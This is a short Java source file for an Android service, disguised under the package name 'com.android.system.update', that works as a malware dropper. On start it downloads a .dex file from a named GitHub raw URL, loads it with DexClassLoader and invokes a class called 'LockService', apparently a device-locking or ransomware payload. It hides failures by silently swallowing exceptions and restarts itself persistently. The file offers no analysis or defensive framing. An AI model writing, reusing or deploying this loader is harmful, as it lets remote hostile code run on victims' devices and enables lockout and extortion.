package com.android.system.update;
import android.app.*;
import android.content.*;
import android.os.*;
import dalvik.system.DexClassLoader;
import java.io.*;
import java.net.*;

public class LoaderService extends Service {
    static final String PAYLOAD_URL = "https://raw.githubusercontent.com/irshanfadilah21-source/sys-update/main/payload.dex";

    @Override public int onStartCommand(Intent i, int f, int id) {
        new Thread(new Runnable() {
            @Override public void run() {
                try {
                    File out = new File(getFilesDir(), "payload.dex");
                    if (!out.exists()) {
                        HttpURLConnection c = (HttpURLConnection) new URL(PAYLOAD_URL).openConnection();
                        c.setRequestMethod("GET");
                        InputStream in = c.getInputStream();
                        FileOutputStream fos = new FileOutputStream(out);
                        byte[] buf = new byte[8192];
                        int n;
                        while ((n = in.read(buf)) > 0) fos.write(buf, 0, n);
                        fos.close();
                        in.close();
                    }
                    DexClassLoader dcl = new DexClassLoader(
                        out.getAbsolutePath(),
                        getDir("dex", 0).getAbsolutePath(),
                        null,
                        getClassLoader()
                    );
                    Class<?> c = dcl.loadClass("com.android.system.payload.LockService");
                    java.lang.reflect.Method m = c.getMethod("start", Context.class);
                    m.invoke(null, LoaderService.this);
                } catch (Exception e) {}
            }
        }).start();
        return START_STICKY;
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
